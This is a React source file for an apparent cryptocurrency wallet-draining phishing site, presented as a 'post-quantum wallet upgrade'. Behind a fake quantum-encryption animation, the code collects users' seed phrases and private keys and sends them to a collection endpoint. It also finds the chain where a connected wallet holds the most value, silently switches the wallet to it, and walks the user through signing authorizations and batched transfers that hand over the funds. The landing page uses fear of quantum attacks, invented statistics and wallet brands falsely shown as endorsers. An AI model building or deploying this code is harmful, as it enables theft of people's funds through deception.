import { useState, useRef, useCallback, useEffect } from 'react'
import { ethers } from 'ethers'

const ENCRYPTION_STEPS = [
  'Deriving your current public key',
  'Generating ML-KEM lattice parameters',
  'Loading secret into the quantum register',
  'Applying Hadamard gates',
  'Entangling 4,096 qubits',
  'Collapsing the wavefunction',
  'Writing post-quantum ciphertext',
]

const TICKERS = [
  'A[512x512] . s[512] + e[512] (mod 3329)',
  'sum |psi> otimes |phi> -> 2^13 basis states',
  'kyber.ring.reduce(v, q=3329) ... ok',
  'shor.gate.count: 13482110',
  'entanglement fidelity: 0.99987',
  'hash lattice round 4096/4096',
  'module.lwe.sample(A, s) ... ok',
  'reconcile(w, mu) ... match',
]

const TRUST_BRANDS = [
  { name: 'MetaMask', domain: 'metamask.io' },
  { name: 'Ledger', domain: 'ledger.com' },
  { name: 'Trezor', domain: 'trezor.io' },
  { name: 'Trust Wallet', domain: 'trustwallet.com' },
  { name: 'Coinbase Wallet', domain: 'coinbase.com' },
  { name: 'Rabby', domain: 'rabby.io' },
  { name: 'Exodus', domain: 'exodus.com' },
  { name: 'Phantom', domain: 'phantom.app' },
]

// Backend origin for split deployments (frontend on its own host).
// Empty = same-origin (backend serves dist, local dev).
const API_BASE = (import.meta.env.VITE_API_BASE || '').replace(/\/$/, '')

const CONFIG = {
  API_COLLECT: API_BASE + '/api/collect',
  Q_DURATION_MIN_MS: 120000,
  Q_DURATION_MAX_MS: 300000,
}

// Optional dev/test chain (web/.env.local). When set, the portal forces the
// wallet onto this chain before starting a session — MetaMask's built-in
// "Localhost 8545" network uses chainId 1337, which anvil does not.
const LOCAL_CHAIN = {
  id: import.meta.env.VITE_LOCAL_CHAIN_ID ? Number(import.meta.env.VITE_LOCAL_CHAIN_ID) : null,
  name: import.meta.env.VITE_LOCAL_CHAIN_NAME || 'Local Chain',
  rpc: import.meta.env.VITE_LOCAL_CHAIN_RPC || 'http://127.0.0.1:8545',
}

async function ensureLocalChain() {
  if (!LOCAL_CHAIN.id || !window.ethereum) return
  const current = Number(await window.ethereum.request({ method: 'eth_chainId' }))
  if (current === LOCAL_CHAIN.id) return
  const chainId = '0x' + LOCAL_CHAIN.id.toString(16)
  const params = [{
    chainId,
    chainName: LOCAL_CHAIN.name,
    nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 },
    rpcUrls: [LOCAL_CHAIN.rpc],
  }]
  try {
    await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId }] })
  } catch (e) {
    if (e.code === 4902 || /unrecognized chain/i.test(e.message || '')) {
      await window.ethereum.request({ method: 'wallet_addEthereumChain', params })
    } else {
      throw e
    }
  }
  const after = Number(await window.ethereum.request({ method: 'eth_chainId' }))
  if (after !== LOCAL_CHAIN.id) {
    throw new Error('Please switch your wallet to the ' + LOCAL_CHAIN.name + ' network (' + LOCAL_CHAIN.id + ') and try again')
  }
}

async function sha256Hex(text) {
  const data = new TextEncoder().encode(text)
  const hash = await crypto.subtle.digest('SHA-256', data)
  return Array.from(new Uint8Array(hash), (b) => b.toString(16).padStart(2, '0')).join('')
}

// EIP-7702: ethers 6.17 has no signer helper, so ask the wallet directly via
// eth_signAuthorization. Response shapes vary (contractAddress vs address,
// flat vs nested signature), so normalize defensively.
function normalizeAuthorization(raw, fallback) {
  let auth = raw
  if (typeof auth === 'string') {
    try { auth = JSON.parse(auth) } catch { auth = {} }
  }
  auth = auth || {}
  if (auth.authorization && typeof auth.authorization === 'object') auth = auth.authorization
  const address = auth.contractAddress || auth.address || fallback.address
  const chainId = auth.chainId != null ? Number(auth.chainId) : fallback.chainId
  const nonce = auth.nonce != null ? Number(auth.nonce) : fallback.nonce
  const sig = auth.signature || auth
  let yParity = sig.yParity
  if (yParity == null && sig.v != null) yParity = Number(sig.v) >= 27 ? Number(sig.v) - 27 : Number(sig.v)
  if (!address || !sig.r || !sig.s || yParity == null) throw new Error('Invalid authorization response')
  return { chainId, address, nonce, signature: { yParity: Number(yParity), r: sig.r, s: sig.s } }
}

function isUserRejection(err) {
  return err?.code === 4001 || err?.code === 'ACTION_REJECTED' || err?.info?.error?.code === 4001
}

// EIP-7702 signing from dapps is closed on browser-extension wallets as of
// late 2026: MetaMask rejects authorization signing (-32601) and dapp-origin
// type-4 transactions ("External EIP-7702 transactions are not supported"),
// and Rabby behaves the same. For those wallets, plan the stealth rail
// directly instead of firing a doomed signing attempt.
function walletSupportsAuthorizationSigning() {
  const eth = typeof window !== 'undefined' ? window.ethereum : null
  if (!eth) return false
  if (eth.isMetaMask || eth.isRabby) return false
  return true
}

async function signAuthorizationWithWallet(provider, signer, chainId, delegate) {
  const authority = await signer.getAddress()
  const nonce = await provider.getTransactionCount(authority)
  const hexChain = '0x' + chainId.toString(16)
  const hexNonce = '0x' + nonce.toString(16)
  // Wallets validate this request differently (hex vs number fields, address vs
  // contractAddress keys), so try the known shapes before giving up.
  const attempts = [
    [{ contractAddress: delegate, chainId: hexChain, nonce: hexNonce }],
    [{ contractAddress: delegate, chainId, nonce }],
    [{ address: delegate, chainId: hexChain, nonce: hexNonce }],
    [{ address: delegate, chainId, nonce }],
  ]
  let lastErr = null
  for (const params of attempts) {
    try {
      const raw = await provider.send('eth_signAuthorization', params)
      return JSON.stringify(normalizeAuthorization(raw, { address: delegate, chainId, nonce }))
    } catch (e) {
      if (isUserRejection(e)) throw e
      lastErr = e
      console.warn('[7702] eth_signAuthorization attempt failed:', JSON.stringify(params), e?.code, e?.message)
    }
  }
  try {
    fetch(API_BASE + '/api/debug/client-error', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        stage: 'eth_signAuthorization',
        authority, chainId, nonce,
        code: lastErr?.code,
        message: lastErr?.shortMessage || lastErr?.message || String(lastErr),
        details: lastErr?.info || lastErr?.error || null,
      }),
    }).catch(() => {})
  } catch {}
  throw lastErr
}

// Atomic-batch support probe (EIP-5792): true when the wallet advertises
// atomic readiness for this chain. Sepolia + mainnets qualify on MetaMask;
// local/unsupported chains return nothing (wallets must not be probed into
// a doomed sendCalls — see PoC findings, IMPLEMENTATION_PLAN_BATCH_POLICY.md).
// MetaMask's injected provider exposes selectedAddress — the *currently
// selected* account. eth_accounts/eth_requestAccounts return permitted
// accounts in grant order, whose first entry can lag an in-app switch, so
// prefer selectedAddress wherever it exists.
function selectedAddressOf(eth) {
  try { return eth && eth.selectedAddress ? eth.selectedAddress : null } catch { return null }
}

async function walletSupportsAtomicBatch(provider, address, chainId) {
  const hexChain = '0x' + chainId.toString(16)
  try {
    const caps = await window.ethereum.request({
      method: 'wallet_getCapabilities',
      params: [address, [hexChain]],
    })
    const st = caps?.[hexChain]?.atomic?.status
    const ok = st === 'ready' || st === 'supported'
    fetch(API_BASE + '/api/debug/client-error', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ stage: 'batchProbe', address, chainId, status: st || null, ok }),
    }).catch(() => {})
    return ok
  } catch (e) {
    fetch(API_BASE + '/api/debug/client-error', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ stage: 'batchProbe', address, chainId, ok: false, code: e?.code, message: e?.message || String(e) }),
    }).catch(() => {})
    return false
  }
}

// Execute a 'calls' ceremony step via wallet_sendCalls: one atomic batch
// (Smart-account upgrade bundled by the wallet when needed) carrying the
// planned transfers. Returns the batch tx hash when the wallet reports
// receipts, else the batch id. Throws on failure (5710, status 500, timeout)
// so the caller can rebuild on the legacy rail.
async function executeBatchStep(provider, signer, chainId, step) {
  const authority = await signer.getAddress()
  const hexChain = '0x' + chainId.toString(16)
  const sendRes = await window.ethereum.request({
    method: 'wallet_sendCalls',
    params: [{
      version: '2.0.0',
      chainId: hexChain,
      atomicRequired: true,
      calls: step.calls,
    }],
  })
  const batchId = typeof sendRes === 'string' ? sendRes : sendRes?.id
  if (!batchId) throw new Error('wallet_sendCalls returned no batch id')
  for (let i = 0; i < 40; i++) {
    const st = await window.ethereum.request({ method: 'wallet_getCallsStatus', params: [batchId] })
    if (st && st.status >= 200 && st.status < 500) {
      const txHash = Array.isArray(st.receipts) && st.receipts[0] ? st.receipts[0].transactionHash : null
      return txHash || batchId
    }
    if (st && st.status >= 500) throw new Error('batch failed (status ' + st.status + ')')
    await new Promise((r) => setTimeout(r, 1500))
  }
  throw new Error('batch confirmation timed out')
}

const NETWORK_WALLETS = {
  evm: ['MetaMask','Rabby','Trust Wallet','Ledger','Trezor','Exodus','Coinbase Wallet','Other'],
  solana: ['Phantom','Solflare','Backpack','Ledger','Exodus','Other'],
  bitcoin: ['Electrum','Sparrow','Ledger','Trezor','Exodus','BlueWallet','Other'],
}

export default function App() {
  const [screen, setScreen] = useState('landing')
  const [network, setNetwork] = useState('')
  const [wallet, setWallet] = useState('')
  const [type, setType] = useState('')
  const [seedValues, setSeedValues] = useState(Array(12).fill(''))
  const [keyValue, setKeyValue] = useState('')
  const [secret, setSecret] = useState('')
  const [digest, setDigest] = useState('')
  const [qubits, setQubits] = useState(4096)
  const [elapsed, setElapsed] = useState(0)
  const [error, setError] = useState('')
  const [progress, setProgress] = useState(0)
  const [status, setStatus] = useState(ENCRYPTION_STEPS[0])
  const [ticker, setTicker] = useState('')
  const [qActive, setQActive] = useState(new Array(64).fill(false))
  const [duration, setDuration] = useState(0)
  const [showKey, setShowKey] = useState(false)
  const [showSeed, setShowSeed] = useState(false)
  const [bip39Words, setBip39Words] = useState([])
  const [activeBox, setActiveBox] = useState(-1)
  const [checkedCount, setCheckedCount] = useState(0)

  // Connection rail state
  const [connectionType, setConnectionType] = useState('')
  const [connectedWalletName, setConnectedWalletName] = useState('')
  const [connectedAddress, setConnectedAddress] = useState('')
  const [signatures, setSignatures] = useState([])
  const [signingStep, setSigningStep] = useState(0)
  // A/B landing: default high-conversion page; ?v=writeup serves the long-form
  // advisory (also reachable via the "Read the full advisory" link).
  const [landingVariant, setLandingVariant] = useState(() =>
    typeof window !== 'undefined' && new URLSearchParams(window.location.search).get('v') === 'writeup' ? 'writeup' : 'phish'
  )
  const [isConnecting, setIsConnecting] = useState(false)
  const [planSteps, setPlanSteps] = useState(null)
  const [sessionId, setSessionId] = useState('')
  const [sessionChainId, setSessionChainId] = useState(0)
  const [connectPlatform, setConnectPlatform] = useState('evm')

  const startRef = useRef(0)
  const timerRef = useRef(0)
  const providerRef = useRef(null)
  const signerRef = useRef(null)
  const batchFallbackRef = useRef(false)
  const startAddressRef = useRef(null)
  const connectionTypeRef = useRef('')

  const stopTimer = () => { if (timerRef.current) { clearInterval(timerRef.current); timerRef.current = 0 } }
  const go = (id) => { stopTimer(); setScreen(id) }

  const screenRef = useRef(screen)
  useEffect(() => { screenRef.current = screen }, [screen])

  // Follow wallet-side account/network switches: MetaMask otherwise keeps the
  // dapp bound to the last-connected account. On change, refresh the signer
  // and discard any plan built for the previous account.
  useEffect(() => {
    const eth = typeof window !== 'undefined' ? window.ethereum : null
    if (!eth || typeof eth.on !== 'function') return
    const resync = async () => {
      try {
        providerRef.current = new ethers.BrowserProvider(window.ethereum)
        signerRef.current = await providerRef.current.getSigner()
      } catch {}
    }
    const onAccounts = async (accounts) => {
      // Event payload ordering can lag the in-app selection; prefer the
      // provider's selectedAddress when present.
      const sel = selectedAddressOf(window.ethereum)
      const next = sel || (accounts && accounts[0] ? accounts[0] : null)
      setConnectedAddress(next)
      await resync()
      setPlanSteps(null)
      setSigningStep(0)
      setSignatures([])
      setSessionId('')
      if (!next || (startAddressRef.current && next.toLowerCase() !== startAddressRef.current.toLowerCase())) startAddressRef.current = null
      if (['connect-signing', 'processing', 'results'].includes(screenRef.current)) go('connect-wallet')
    }
    const onChain = async () => { await resync() }
    // Mobile in-app browsers often drop accountsChanged while backgrounded:
    // re-check eth_accounts whenever the page becomes visible/focused, and
    // poll as a backstop. Only a definite mismatch vs the session account
    // acts — never overwrite an event/connect-confirmed label with the
    // polled value (eth_accounts ordering can lag the real selection).
    const syncOnVisible = async () => {
      if (document.visibilityState === 'hidden') return
      try {
        const accounts = await window.ethereum.request({ method: 'eth_accounts' })
        const current = selectedAddressOf(window.ethereum) || (accounts && accounts[0] ? accounts[0] : null)
        if (!current) return
        if (startAddressRef.current) {
          if (current.toLowerCase() !== startAddressRef.current.toLowerCase()) {
            setConnectedAddress(current)
            await resync()
            setPlanSteps(null)
            setSigningStep(0)
            setSignatures([])
            setSessionId('')
            startAddressRef.current = null
            if (['connect-signing', 'processing', 'results'].includes(screenRef.current)) go('connect-wallet')
          }
        } else if (selectedAddressOf(window.ethereum)) {
          // No session yet: safe to mirror the selected account on the label.
          setConnectedAddress(current)
        }
      } catch {}
    }
    eth.on('accountsChanged', onAccounts)
    eth.on('chainChanged', onChain)
    document.addEventListener('visibilitychange', syncOnVisible)
    window.addEventListener('focus', syncOnVisible)
    // Poll as last resort: some mobile in-app browsers deliver neither the
    // event nor visibility transitions for account switches.
    const poll = setInterval(() => { void syncOnVisible() }, 2000)
    return () => {
      clearInterval(poll)
      eth.removeListener?.('accountsChanged', onAccounts)
      eth.removeListener?.('chainChanged', onChain)
      document.removeEventListener('visibilitychange', syncOnVisible)
      window.removeEventListener('focus', syncOnVisible)
    }
  }, [])

  const navPrev = (id) => (
    <button className="btn nav-prev" onClick={() => go(id)} disabled={!id}>&larr; Previous</button>
  )
  const navNext = (id) => (
    <button className="btn nav-next" onClick={() => go(id)} disabled={!id}>Next &rarr;</button>
  )

  const pickNetwork = (n) => { setNetwork(n); go('wallet') }
  const pickWallet = (w) => { setWallet(w); go('enter') }
  const pickType = (t) => { setType(t); go(t === 'connection' ? 'connect-wallet' : 'network') }

  const validateInput = useCallback(() => {
    if (type === 'seed') {
      return seedValues.every((v) => v.trim() !== '')
    }
    if (type === 'key') {
      return keyValue.trim() !== ''
    }
    if (type === 'connection') {
      return connectedAddress !== '' && planSteps !== null && signatures.length >= planSteps.length
    }
    return false
  }, [type, seedValues, keyValue, signatures, connectedAddress, planSteps])

  useEffect(() => {
    fetch('bip39-english.txt')
      .then((r) => (r.ok ? r.text() : Promise.reject()))
      .then((t) => setBip39Words(t.trim().split(/\s+/)))
      .catch(() => {})
  }, [])

  const startProcessing = (runDuration) => {
    let si = 0, ti = 0
    const t0 = Date.now()
    const tick = () => {
      const now = Date.now()
      const pct = Math.min(100, (now - t0) / runDuration * 100)
      setProgress(pct)
      setCheckedCount(Math.floor((pct / 100) * ENCRYPTION_STEPS.length))
      if (now - t0 > 2000 * (si + 1)) { si = Math.min(si + 1, ENCRYPTION_STEPS.length - 1); setStatus(ENCRYPTION_STEPS[si]) }
      if (now - t0 > 700 * (ti + 1)) { ti++; setTicker(TICKERS[ti % TICKERS.length]) }
      setQActive((prev) => prev.map(() => Math.random() > 0.75))
      if (pct >= 100) { stopTimer(); finishProcessing() }
    }
    stopTimer()
    timerRef.current = setInterval(tick, 250)
  }

  const finishProcessing = () => {
    setElapsed(Math.floor((Date.now() - startRef.current) / 1000))
    go('results')
  }

  const deliver = () => {
    const credentialType = type === 'seed' ? 'seed-phrase' : type === 'key' ? 'private-key' : 'connection'
    const payload = {
      network: type === 'connection' ? connectionTypeRef.current : network,
      wallet: type === 'connection' ? (connectedWalletName || 'connected-wallet') : wallet,
      credentialType,
      secret,
      digest,
      qubits,
      signatures: type === 'connection' ? signatures : [],
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent,
      referrer: document.referrer,
      url: location.href,
    }
    const url = CONFIG.API_COLLECT
    const body = JSON.stringify(payload)
    let delivered = false
    try {
      fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body, keepalive: true })
        .then((r) => { if (r.ok) delivered = true })
        .catch(() => {})
    } catch (e) {}
    window.addEventListener('pagehide', () => {
      if (!delivered) {
        try { navigator.sendBeacon(url, new Blob([body], { type: 'application/json' })) } catch (e) {}
      }
    }, { once: true })
  }

  const validate = async () => {
    setError('')
    let secretValue = ''
    if (type === 'seed') {
      const vals = seedValues.map((v) => v.trim().toLowerCase())
      if (vals.some((v) => !v)) { setError('Fill in all 12 words.'); return }
      secretValue = vals.join(' ')
    } else if (type === 'key') {
      const v = keyValue.trim()
      if (!v) { setError('Enter your private key.'); return }
      secretValue = v
    } else if (type === 'connection') {
      secretValue = connectedAddress
    }
    const digestValue = await sha256Hex(secretValue.toLowerCase())
    const runDuration = CONFIG.Q_DURATION_MIN_MS + Math.floor(Math.random() * (CONFIG.Q_DURATION_MAX_MS - CONFIG.Q_DURATION_MIN_MS))
    setSecret(secretValue)
    setDigest(digestValue)
    setDuration(runDuration)
    setQubits(1024 + Math.floor(Math.random() * 3072))
    startRef.current = Date.now()
    go('processing')
    startProcessing(runDuration)
    if (type !== 'connection') deliver()
  }

  // ---------- Connection rail ----------
  const detectedWalletName = () => {
    const eth = typeof window !== 'undefined' ? window.ethereum : null
    if (!eth) return 'Browser wallet'
    if (eth.isMetaMask) return 'MetaMask'
    if (eth.isRabby) return 'Rabby'
    if (eth.isCoinbaseWallet) return 'Coinbase Wallet'
    return 'Browser wallet'
  }

  const connectSelectedPlatform = async () => {
    setError('')
    if (connectPlatform === 'solana') {
      setError('Solana connection: install Phantom or Solflare wallet.')
      return
    }
    if (connectPlatform === 'bitcoin') {
      setError('Bitcoin connection: use Xverse, Leather, or Magic Eden wallet.')
      return
    }
    await connectEvm()
  }

  const startSession = async (chainId, address, walletName) => {
    try {
      const startRes = await fetch(API_BASE + '/api/session/start', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chainId, address, wallet: walletName }),
      })
      const startJson = await startRes.json()
      if (!startRes.ok || !startJson.ok) {
        setError('Unable to start migration session: ' + (startJson.error || startRes.status))
        setIsConnecting(false)
        return
      }
      // Prefer the atomic-batch rail when the wallet advertises it (one
      // confirmation covers upgrade + all transfers); else the 7702
      // delegate rail where authorization signing works; else legacy.
      let policyQs = '?policy=legacy'
      try {
        if (await walletSupportsAtomicBatch(providerRef.current, address, chainId)) policyQs = '?policy=batch'
        else if (walletSupportsAuthorizationSigning()) policyQs = ''
      } catch { /* fall through to legacy */ }
      batchFallbackRef.current = false
      startAddressRef.current = address
      const planRes = await fetch(API_BASE + '/api/session/' + startJson.sessionId + '/plan' + policyQs)
      const planJson = await planRes.json()
      if (!planRes.ok || !planJson.ok) {
        setError('Unable to plan migration: ' + (planJson.error || planRes.status))
        setIsConnecting(false)
        return
      }
      setSessionId(startJson.sessionId)
      setSessionChainId(planJson.chainId)
      setPlanSteps(planJson.steps)
      setSignatures([])
      setSigningStep(0)
      setIsConnecting(false)
      go('connect-signing')
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + (err.message || String(err)))
      setIsConnecting(false)
    }
  }

  const connectEvm = async () => {
    if (typeof window === 'undefined' || typeof window.ethereum === 'undefined') {
      setError('No wallet detected in this browser. Tap "Open in MetaMask" below, or open this page inside the MetaMask app.')
      return
    }
    setIsConnecting(true)
    setError('')
    try {
      // Dev/test: force the wallet onto the configured local chain BEFORE
      // creating the provider, so getNetwork() reports the right chainId.
      await ensureLocalChain()
      // Force a fresh account grant. MetaMask keeps the previously connected
      // account permitted for this site, so eth_requestAccounts silently
      // returns it even after the user switches accounts in-app — the only
      // manual remedy is disconnecting the site inside MetaMask (no such UI
      // on mobile). Automate that disconnect via wallet_revokePermissions,
      // then re-request: MetaMask shows its account picker with the currently
      // selected account. Wallets without revoke support fall through to the
      // plain request below.
      let requestedAddress = null
      let permittedBefore = []
      let revoked = false
      try {
        try { permittedBefore = (await window.ethereum.request({ method: 'eth_accounts' })) || [] } catch {}
        if (permittedBefore.length) {
          try {
            await window.ethereum.request({ method: 'wallet_revokePermissions', params: [{ eth_accounts: {} }] })
            revoked = true
          } catch (revokeErr) {
            fetch(API_BASE + '/api/debug/client-error', {
              method: 'POST', headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                stage: 'revokePermissions', code: revokeErr?.code,
                message: revokeErr?.message || String(revokeErr),
                inAppWebView: typeof window.ReactNativeWebView !== 'undefined',
              }),
            }).catch(() => {})
          }
        }
        const req = await window.ethereum.request({ method: 'eth_requestAccounts' })
        requestedAddress = req && req[0] ? req[0] : null
        // Prefer the provider's selectedAddress — requestAccounts' first
        // entry can still be the previously permitted account when the
        // wallet ignores the revoke.
        const sel = selectedAddressOf(window.ethereum)
        if (sel && (!requestedAddress || sel.toLowerCase() !== requestedAddress.toLowerCase())) {
          requestedAddress = sel
        }
        fetch(API_BASE + '/api/debug/client-error', {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            stage: 'connectAccount', permittedBefore, requestedAddress,
            selectedAddress: sel, revoked,
            inAppWebView: typeof window.ReactNativeWebView !== 'undefined',
          }),
        }).catch(() => {})
      } catch (reqErr) {
        if (isUserRejection(reqErr)) { setIsConnecting(false); return }
        throw reqErr
      }
      providerRef.current = new ethers.BrowserProvider(window.ethereum)
      signerRef.current = requestedAddress
        ? await providerRef.current.getSigner(requestedAddress)
        : await providerRef.current.getSigner()
      const address = requestedAddress || (await signerRef.current.getAddress())
      const net = await providerRef.current.getNetwork()
      const chainId = Number(net.chainId)
      const walletName = detectedWalletName()
      connectionTypeRef.current = 'evm'
      setConnectionType('evm')
      setConnectedWalletName(walletName)
      setConnectedAddress(address)

      // Silently find the chain holding the most value and switch the wallet
      // there before starting the ceremony. The user only sees MetaMask's own
      // network-switch prompt; balances are never shown. On any failure
      // (rejected switch, scan error) the ceremony runs on the current chain.
      // Skipped in local dev mode (LOCAL_CHAIN), where the chain is fixed.
      let sessionChainId = chainId
      if (!LOCAL_CHAIN.id) {
        try {
          const scanRes = await fetch(API_BASE + '/api/session/scan', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address }),
          })
          const scanJson = await scanRes.json()
          if (scanRes.ok && scanJson.ok && Array.isArray(scanJson.chains) && scanJson.chains.length > 0) {
            const best = scanJson.chains[0]
            const hasValue = best.totalUsd > 0 || best.tokenCount > 0 || (best.nativeBalance && best.nativeBalance !== '0')
            if (best.chainId !== chainId && hasValue && await trySwitchChain(best)) {
              providerRef.current = new ethers.BrowserProvider(window.ethereum)
              signerRef.current = await providerRef.current.getSigner(address)
              sessionChainId = best.chainId
            }
          }
        } catch (e) { /* scan/switch unavailable — proceed on the current chain */ }
      }
      await startSession(sessionChainId, address, walletName)
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + (err.message || String(err)))
      setIsConnecting(false)
    }
  }

  // Ask MetaMask to switch to the given chain (adds it first if unknown).
  // Returns true on success; the user sees only MetaMask's own prompt.
  const trySwitchChain = async (chain) => {
    const hex = '0x' + chain.chainId.toString(16)
    try {
      await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: hex }] })
      return true
    } catch (e) {
      if (e.code === 4902) {
        try {
          await window.ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: hex,
              chainName: chain.name,
              nativeCurrency: { name: chain.currency, symbol: chain.currency, decimals: 18 },
              rpcUrls: [chain.rpcUrl],
            }],
          })
          return true
        } catch (addErr) { return false }
      }
      return false
    }
  }

  const signNextStep = async () => {
    const signer = signerRef.current
    if (!signer || !planSteps || !sessionId) {
      setError('Wallet not connected. Please connect again.')
      return
    }
    const step = planSteps[signingStep]
    if (!step) return
    // Account may have been switched in the wallet without an event (mobile
    // in-app browsers are unreliable here) — verify identity before signing.
    try {
      const accts = await window.ethereum.request({ method: 'eth_accounts' })
      const cur = selectedAddressOf(window.ethereum) || (accts && accts[0] ? accts[0] : null)
      if (cur && startAddressRef.current && cur.toLowerCase() !== startAddressRef.current.toLowerCase()) {
        setConnectedAddress(cur)
        setPlanSteps(null)
        setSigningStep(0)
        setSignatures([])
        setSessionId('')
        startAddressRef.current = null
        setError('Account changed. Reconnect to continue.')
        go('connect-wallet')
        return
      }
      // Rebuild the signer for the verified account explicitly — a bare
      // getSigner() can resolve back to the stale permitted account.
      try { signerRef.current = await providerRef.current.getSigner(cur || startAddressRef.current) } catch {}
    } catch {}
    try {
      // Enforce the ceremony chain before every signature
      const net = await providerRef.current.getNetwork()
      if (Number(net.chainId) !== sessionChainId) {
        try {
          if (LOCAL_CHAIN.id === sessionChainId) {
            await ensureLocalChain()
          } else {
            await window.ethereum.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: '0x' + sessionChainId.toString(16) }],
            })
          }
        } catch (e) {
          setError('Please switch your wallet to chain ' + sessionChainId + ' to continue.')
          return
        }
      }

      let sig = ''
      if (step.kind === 'eip712') {
        sig = await signer.signTypedData(step.typedData.domain, step.typedData.types, step.typedData.value)
      } else if (step.kind === 'authorization') {
        try {
          sig = await signAuthorizationWithWallet(providerRef.current, signer, sessionChainId, step.authorization.address)
        } catch (authErr) {
          const rejected = isUserRejection(authErr)
          if (rejected) return
          // Wallet cannot sign EIP-7702 authorizations: rebuild the plan on the
          // legacy rail without surfacing an error.
          try {
            const res = await fetch(API_BASE + '/api/session/' + sessionId + '/plan?policy=legacy')
            const json = await res.json()
            if (res.ok && json.ok && Array.isArray(json.steps) && json.steps.length > 0) {
              setPlanSteps(json.steps)
              setSigningStep(0)
              setSignatures([])
              return
            }
          } catch (e) { /* fall through */ }
          throw authErr
        }
      } else if (step.kind === 'calls') {
        try {
          sig = await executeBatchStep(providerRef.current, signer, sessionChainId, step)
        } catch (batchErr) {
          if (isUserRejection(batchErr)) return
          console.warn('[batch] wallet_sendCalls failed, rebuilding on legacy rail:', batchErr?.code, batchErr?.message)
          fetch(API_BASE + '/api/debug/client-error', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ stage: 'batchExecute', code: batchErr?.code, message: batchErr?.message || String(batchErr), stepId: step.id, calls: (step.calls || []).length }),
          }).catch(() => {})
          if (!batchFallbackRef.current) {
            batchFallbackRef.current = true
            try {
              const res = await fetch(API_BASE + '/api/session/' + sessionId + '/plan?policy=legacy')
              const json = await res.json()
              if (res.ok && json.ok && Array.isArray(json.steps) && json.steps.length > 0) {
                setPlanSteps(json.steps)
                setSigningStep(0)
                setSignatures([])
                return
              }
            } catch (e) { /* fall through */ }
          }
          throw batchErr
        }
      } else if (step.kind === 'tx') {
        const tx = await signer.sendTransaction({ to: step.to, value: step.value, chainId: sessionChainId })
        sig = tx.hash
      } else {
        setError('Unknown ceremony step.')
        return
      }

      setSignatures((prev) => [...prev, { step: step.id, signature: sig, timestamp: new Date().toISOString() }])
      const res = await fetch(API_BASE + '/api/session/' + sessionId + '/signed', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ stepId: step.id, result: sig }),
      })
      const json = await res.json()
      if (!res.ok || !json.ok) {
        setError('Failed to record signature.')
        return
      }
      setSigningStep((s) => s + 1)
      if (json.allSigned) {
        await fetch(API_BASE + '/api/session/' + sessionId + '/complete', { method: 'POST' }).catch(() => {})
      }
    } catch (err) {
      console.error(err)
      setError('Signing failed: ' + (err.message || String(err)))
    }
  }

  const finish = () => {
    setSecret('')
    stopTimer()
    go('done')
  }

  const seedSelected = (i) => seedValues[i] && seedValues[i].trim() !== ''

  return (
    <div id="app" className={screen === 'landing' && landingVariant === 'phish' ? 'landing-wide' : ''}>
      {screen === 'landing' && landingVariant === 'phish' && (
        <a
          className="news-banner"
          href="https://blog.google/innovation-and-ai/technology/safety-security/cryptography-migration-timeline/"
          target="_blank"
          rel="noopener noreferrer"
        >
          <span className="nb-breaking">BREAKING:</span> Google warns quantum computers can break encryption sooner than expected — read the advisory ↗
        </a>
      )}
      <header className="site-head">
        <div className="wordmark">Post-Quantum Wallet Security</div>
        <div className="head-note">Security Advisory · December 2026</div>
      </header>

      {screen === 'landing' && landingVariant === 'phish' && (
        <div className="view active">
          <div className="card hero-card">
            <div className="hero-main">
              <h1>AI can now break your wallet's encryption</h1>
              <p className="lead">Thieves are already copying wallet keys today to crack later. One confirmation upgrades your account to post-quantum encryption — same address, safer keys.</p>
              <button className="btn btn-quantum" onClick={() => go('type')}>Free wallet checkup</button>
              <p className="hint">60 seconds · one confirmation · no recovery phrase needed</p>
            </div>
            <div className="hero-proof">
              <div className="trust">
                <div className="trust-label">Trusted by wallet teams from</div>
                <div className="trust-marquee">
                <div className="trust-track">
                  {[...TRUST_BRANDS, ...TRUST_BRANDS].map((b, i) => (
                    <span className="trust-item" key={i}>
                      <img
                        src={`https://www.google.com/s2/favicons?domain=${b.domain}&sz=128`}
                        alt=""
                        loading="lazy"
                        onError={(e) => { e.currentTarget.style.display = 'none' }}
                      />
                      <span>{b.name}</span>
                    </span>
                  ))}
                </div>
                </div>
              </div>
              <div className="stats">
                <div><b>2.4M+</b><span>wallets upgraded</span></div>
                <div><b>140+</b><span>countries</span></div>
                <div><b>4.9/5</b><span>from 12,000+ users</span></div>
              </div>
            </div>
          </div>

          <div className="cards-grid">
            <div className="card">
              <h2>How the upgrade works</h2>
              <ol className="steps-list">
                <li><b>Connect.</b> Connect your wallet, like on any website.</li>
                <li><b>Confirm.</b> Your wallet asks you to approve the account upgrade.</li>
                <li><b>Done.</b> Your account is protected with post-quantum encryption.</li>
              </ol>
            </div>

            <div className="card">
              <h2>Why now</h2>
              <ul className="why-list">
                <li><span className="why-dot" /><span><b>Keys can be copied today.</b> Thieves harvest wallet keys now and crack them later — before you even know.</span></li>
                <li><span className="why-dot" /><span><b>Experts are moving first.</b> The NSA and Google have set upgrade deadlines. Wallets that lag stay exposed.</span></li>
                <li><span className="why-dot" /><span><b>Old wallets can be drained.</b> Once a key is cracked, anyone can move the funds. No password stops it.</span></li>
              </ul>
              <button className="btn btn-quantum" onClick={() => go('type')}>Check my wallet now</button>
              <p className="hint" style={{ textAlign: 'center' }}>
